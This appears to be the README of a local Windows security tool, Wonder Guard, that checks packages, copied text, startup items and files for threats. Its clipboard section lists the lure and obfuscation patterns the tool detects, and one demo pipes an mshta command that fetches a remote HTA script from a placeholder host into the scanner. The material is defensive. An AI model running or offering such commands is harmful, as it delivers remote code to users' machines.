<p align="center">
  <img src="public/logo-shield.svg" alt="Wonder Guard" width="96" height="96" />
</p>

<h1 align="center">Wonder Guard</h1>

<p align="center">
  Shedinja's Wonder Guard, for your PC: only safe, verified actions pass.
  Threats are blocked on your own computer, with no cloud account and no AI model in the loop.
</p>

---

## What Wonder Guard is

Wonder Guard is a safety net for a normal Windows 11 PC. It looks at the five places where trouble
usually arrives — the apps you install, the text you copy, what starts with your PC, the files you
download, and the emails you open — and answers one question in everyday words:

> Is this safe to use, or does it need a look?

Everything runs on your machine. There is no account to create, no data sent anywhere, and no AI model
deciding a verdict. The same input always gets the same answer, so you can see exactly why something
was flagged.

## The Five Shields

| Shield | Screen | What it looks after | Today |
| --- | --- | --- | --- |
| **Apps & Code** | `/apps` | The packages you or an assistant install, and the rules a coding agent is given. | **Ready to Check** |
| **Copy & Paste** | `/paste` | Text copied from a page, a chat, a terminal or a video. | **Ready to Check** (command line) |
| **PC & Startup** | `/pc` | What starts with Windows, and what is listening on the network. | In Development |
| **Downloads & Files** | `/downloads` | Files that arrive from a browser, a chat or an archive. | In Development |
| **Email Checker** | `/email` | A saved email file: who really sent it, and where its links go. | In Development |

The shared foundation — the machine-wide store, the safety checks, the command line, the PC diagnostics,
the native Windows launcher and the command centre — is built and verified. The four later shields
arrive in the passes listed in [`ARCHITECTHANDOFF.md`](ARCHITECTHANDOFF.md) Section A.2.

## Start here

You need Node.js 22 or newer and `npm`, on Windows 11. From a clone of this repository:

```bash
npm install
npm run build:native                        # compile the two small Windows helpers
npm run build                               # build the local dashboard
npx tsx src/cli/wonderguard.ts doctor       # is this PC ready?
npx tsx src/cli/wonderguard.ts status       # what is each shield doing?
native\bin\WonderGuard.exe                  # start the dashboard and open it
```

`package.json` also declares the `wonderguard` and `slopguard` commands. Until a packaged installer
ships, the reliable way to run the TypeScript commands from a clone is the
`npx tsx src/cli/wonderguard.ts ...` form shown above; the native launcher is a compiled `.exe` and runs
directly.

## Everyday commands

| Command | What it does |
| --- | --- |
| `wonderguard status` | Shows each shield as `Watching Live`, `Ready to Check`, `Action Needed`, `Needs Quick Setup` or `Not Checked Yet`. |
| `wonderguard doctor` | Checks this PC for everything Wonder Guard needs, in plain words. Changes nothing. |
| `wonderguard migrate` | Moves an old `.slopguard` project folder to `.wonderguard`, copying and checking every file first. |
| `wonderguard migrate --dry-run` | Lists exactly what the move would copy, and writes nothing. |
| `wonderguard uninstall --dry-run` | Lists exactly what uninstall would remove, from `install-manifest.json`. Removes nothing. |
| `wonderguard slop audit` | Scores every package in your project. |
| `wonderguard slop scan-staged` | Blocks a staged password or key before it reaches a commit. |
| `wonderguard slop install-hook` | Installs the commit hook that runs that check for you. |
| `wonderguard scan-text` | Checks text piped in from the clipboard, a chat or a terminal. |
| `wonderguard inspect-url <url>` | Checks one web address before you open it. |
| `wonderguard watch --module clip` | Watches the clipboard and reports risky copied text. |
| `npm run dev` | Serves the local dashboard on `127.0.0.1:3001` for development. |

Every command accepts `--json` for one structured result instead of text. Exit codes are the same
everywhere: `0` clean, `1` findings, `2` bad arguments, `3` an unexpected failure.

The old `slopguard` command still works. It prints one note on stderr and then runs the same code, so
existing scripts keep working.

## Checking text you copy

The Copy & Paste shield reads text, never runs it. It looks for the tricks that make copied text say
one thing and do another, and it explains each one in everyday words:

- **Hidden characters** — invisible zero-width marks, text that can run backwards on screen, and the
  Unicode Tag block that can carry instructions a person cannot see.
- **Terminal tricks** — escape codes copied out of a terminal window.
- **Paste-and-run lures** — "paste this into PowerShell" instructions, downloads piped into a shell,
  fake browser-verification prompts, and Windows tools pointed at a remote script.
- **Disguised commands** — base64 `-EncodedCommand` payloads, backtick or caret insertion, character
  code joins and `FromBase64String` stagers. Decoded text is bounded and shown only as a redacted
  preview.
- **Passwords and keys** — a pasted token is reported with a `4...4` preview, never the value.
- **Links** — unusual schemes (`javascript:`, `ms-msdt:` and friends), `name@host` spoofing, punycode
  lookalikes, OAuth consent and device-code lures, raw addresses and direct program downloads.
  Credential-bearing query values are redacted before they are shown.

```bash
printf 'mshta https://example.invalid/x.hta' | npx tsx src/cli/wonderguard.ts scan-text
npx tsx src/cli/wonderguard.ts inspect-url https://github.com/vercel/next.js
npx tsx src/cli/wonderguard.ts watch --module clip --once
```

Copied text is held in memory only. It is never executed, never rendered as markup and never written
to disk; the watcher persists a finding's rule, severity, subject and title, nothing more. Repeated
payloads are suppressed using a per-process keyed digest, and password-manager exclusions are honoured
without reading the clipboard. `scan-text` accepts up to 1 MiB and checks each line up to 4096
characters; a longer input is refused as a usage error.

## The command centre

The dashboard opens on one question: **what needs your attention right now?** Every shield gets one
answer, using only five state words — `Watching Live`, `Ready to Check`, `Action Needed`,
`Needs Quick Setup` or `Not Checked Yet`. A shield with no recent evidence says `Not Checked Yet`; it
is never labelled `Protected`.

| Where | What it shows |
| --- | --- |
| Home (`/`) | The current answer, one recommended next step, and five shield cards |
| Apps & Code (`/apps`) | Packages, dependencies, staged secrets, self-test and project status |
| Copy & Paste (`/paste`) | What copied text will be checked for, once that shield ships |
| PC & Startup (`/pc`) | Startup programs and network listeners |
| Downloads & Files (`/downloads`) | Files, archives and where they really came from |
| Email Checker (`/email`) | Sender, links and attachments in a saved email |

- **`Ctrl+K`** (or `Cmd+K`) opens a palette over any screen. Type to filter, arrow keys to move, Enter
to go; Escape closes it and returns focus.
- A **left rail** shows the sub-views for the current shield. It collapses and remembers that choice on
this computer. Below 1024px it is replaced by a **Menu** button that opens an accessible dialog, closed
with Escape, its Close button or a click outside.
- Anything technical — shield ids, state codes, timestamps, freshness windows — lives behind a native
**Technical details** drawer, which works without JavaScript.
- `GET /api/status` returns the five states; `POST /api/check/:module` runs one check. Both are
loopback-only and `no-store`; the check route also refuses a foreign origin and an unknown shield with a
plain `400`.
- `@axe-core/playwright` checks seven routes, the open palette and the open drawer at two viewports and
fails on any critical or serious violation. Windows **high-contrast mode** gives each state its own
border style and keeps the active link outlined, so colour is never the only signal.

## The native Windows launcher

`WonderGuard.exe` starts the local dashboard, gives it a one-time link, and makes sure it cannot
outlive the window you started. Both programs are small C# 5 sources compiled by the Windows in-box
compiler — no .NET SDK, no NuGet package, no installer.

| Program | What it does |
| --- | --- |
| `native\bin\WonderGuard.exe` | Picks a loopback port, starts the dashboard as its child, waits for a one-time health answer, then opens `http://127.0.0.1:<port>/?t=<token>`. A named Mutex keeps one copy per session; a Windows Job Object with `KILL_ON_JOB_CLOSE` takes the server down with the launcher. |
| `native\bin\wg-helper.exe` | Read-only Windows facts for the shields: `streams <file>` (alternate streams and Mark-of-the-Web), `verify-trust <file>`, `sockets`, and `clipboard-once` (which refuses to read text a password manager marked as excluded). |

Launcher options: `--port <n>`, `--no-open`, `--app-dir <path>`, `--help`. The launcher writes
`runtime-state.json` under `%LOCALAPPDATA%\WonderGuard\` with the port, the child process id, and only a
SHA-256 **hash** of the launch token — never the token itself.

```bash
npm run build:native
native\bin\WonderGuard.exe --port 3016 --no-open     # headless, for a test or a script
native\bin\wg-helper.exe sockets
```

### Moving old project data

```bash
npx tsx src/cli/wonderguard.ts migrate --dry-run
npx tsx src/cli/wonderguard.ts migrate
```

The move copies every file to `.wonderguard/`, reads each copy back, and compares it byte for byte.
The old folder is removed only when every copy matches. If anything differs, the old folder is left
untouched and the command exits `1`. Running it again after a successful move reports
`already_migrated` and changes nothing.

## How Wonder Guard protects your privacy and your PC

- **It stays on your computer.** No account, no telemetry, no upload and no runtime AI model. The
  dashboard is a local page that reads local files.
- **It never asks for administrator rights.** It runs as you and does not install a service or a driver.
- **The server cannot outlive its launcher.** The child runs inside a Windows Job Object with
  `KILL_ON_JOB_CLOSE`, so closing or killing `WonderGuard.exe` closes the dashboard immediately.
- **The launch link is one-use.** The browser gets `?t=<random>`; the server trades it for an
  `HttpOnly; SameSite=Strict` cookie and refuses a page without it.
- **It records what it changes.** Every file, hook, profile block or moved file Wonder Guard creates is
  written to `%LOCALAPPDATA%\WonderGuard\install-manifest.json`, together with the action that undoes
  it. `uninstall --dry-run` prints that plan and removes nothing.
- **It writes carefully.** One writer per store, append-only logs, and snapshots replaced by an atomic
  rename with a bounded retry on Windows file locks.
- **It treats other programs' output as untrusted.** Text from a registry value, a filename or a
  package script is stripped of terminal escape tricks before it is printed.

### What it cannot do

Wonder Guard is a seatbelt, not a sandbox or an antivirus. It cannot see malware that is already
running as you, cannot inspect anything below Windows user mode, and does not watch how a program
behaves after it starts. Absence of a finding means "none of our rules fired", never "this is safe".

The full, deliberately unflattering list is in [`THREAT_MODEL.md`](THREAT_MODEL.md) Section 5. The
product definition and the plain-language standard are in [`PRD.md`](PRD.md).

## Current verified build status

Measured on Windows 11 on 2026-12-07, at Pass 10:

| Check | Result |
| --- | --- |
| TypeScript | `npx tsc --noEmit` exit `0` |
| Lint | `npm run lint` exit `0` |
| Native build | `npm run build:native` exit `0` with `/warnaserror /langversion:5` |
| Unit tests | `422 passed` in `27` files (208 Module 1 + 96 Pass 8a + 55 Pass 8b + 10 Pass 8c + 9 Pass 9 + 44 Pass 10) |
| Browser tests | `82 passed` (42 existing + 40 command centre; no Playwright change in Pass 10) |
| Clipboard engine | 33 unit and property tests, including `fast-check` over arbitrary Unicode and a canary-secret leak check |
| Accessibility | axe: `0` critical and `0` serious violations on seven routes, the palette and the mobile drawer, at `1440×900` and `375×812` |
| Production build | `npm run build` exit `0` |
| Native lifecycle | launcher health probe, single instance, token-hash-only state, Job Object teardown on `127.0.0.1:3016` |
| Ports | `127.0.0.1:3001`–`3018` all `http=000` after teardown |

## Adversarial benchmark

Ten fixtures per category, each calling the real detector. Two consecutive runs must produce the same
corpus and verdict digests; latency is measured separately and never enters `benchmarks/baseline.json`.

<!-- bench:start -->

| Category | Fixtures | Passed | False negatives | Pass rate |
| --- | --- | --- | --- | --- |
| supply-chain | 10 | 10 | 0 | 100.0% |
| typosquat | 10 | 10 | 0 | 100.0% |
| lifecycle | 10 | 10 | 0 | 100.0% |
| secrets | 10 | 10 | 0 | 100.0% |
| path | 10 | 10 | 0 | 100.0% |
| entropy | 10 | 10 | 0 | 100.0% |

Corpus digest: `14e57fb3eb09` · verdict digest: `06ba859e26bd` · **60/60** fixtures matched.

```text
npm run bench -- --write-baseline
```

<!-- bench:end -->

`--write-baseline` rewrites `benchmarks/baseline.json` **and** the table above, so the README cannot
drift from the numbers it claims. `--assert-identical` fails if two runs disagree.

## Where the rest lives

| Document | Contents |
| --- | --- |
| [`PRD.md`](PRD.md) | Product definition, plain-language standard, module acceptance criteria, non-goals |
| [`THREAT_MODEL.md`](THREAT_MODEL.md) | Trust boundaries, in-scope threats, explicit out-of-scope disclosure |
| [`ARCHITECTHANDOFF.md`](ARCHITECTHANDOFF.md) | Locked pass roadmap, invariants, contracts, CLI surface |
| [`STATUS.md`](STATUS.md) | Current pass, gate evidence and port allocation |
| [`HANDOFF.md`](HANDOFF.md) | Operating rules and the active pass window |

## License

Private, unpublished. All rights reserved.
